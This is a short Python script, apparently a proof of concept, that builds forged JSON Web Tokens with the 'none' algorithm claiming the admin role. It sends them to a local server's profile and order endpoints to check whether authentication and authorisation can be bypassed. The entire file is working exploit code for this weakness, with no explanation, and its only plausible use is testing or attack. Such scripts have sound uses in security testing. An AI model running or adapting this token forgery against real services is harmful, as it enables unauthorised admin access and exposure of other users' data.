import base64, json, http.client


def b64(o):
    return base64.urlsafe_b64encode(
        json.dumps(o, separators=(',', ':')).encode()
    ).rstrip(b'=').decode()


def call(tok, path='/api/user/profile'):
    c = http.client.HTTPConnection('127.0.0.1', 8899, timeout=10)
    h = {}
    if tok:
        h['Authorization'] = 'Bearer ' + tok
    c.request('GET', path, headers=h)
    r = c.getresponse()
    return r.status, r.read().decode('utf-8', 'replace')


tok = (b64({"alg": "none", "typ": "JWT"}) + "." +
       b64({"user": "admin", "role": "admin", "tenant": "default"}) + ".")
tu = (b64({"alg": "none", "typ": "JWT"}) + "." +
      b64({"user": "bob", "role": "user", "tenant": "default"}) + ".")

print("[*] admin token:", tok)
print("[1] profile no-token  =>", call(None))
print("[2] profile alg=none  =>", call(tok))
print("[3] profile role=user =>", call(tu))
print("[4] orders/1 no-token =>", call(None, '/api/orders/1'))
print("[5] orders/1 alg=none =>", call(tok, '/api/orders/1'))
print("[6] orders/2 alg=none =>", call(tok, '/api/orders/2'))
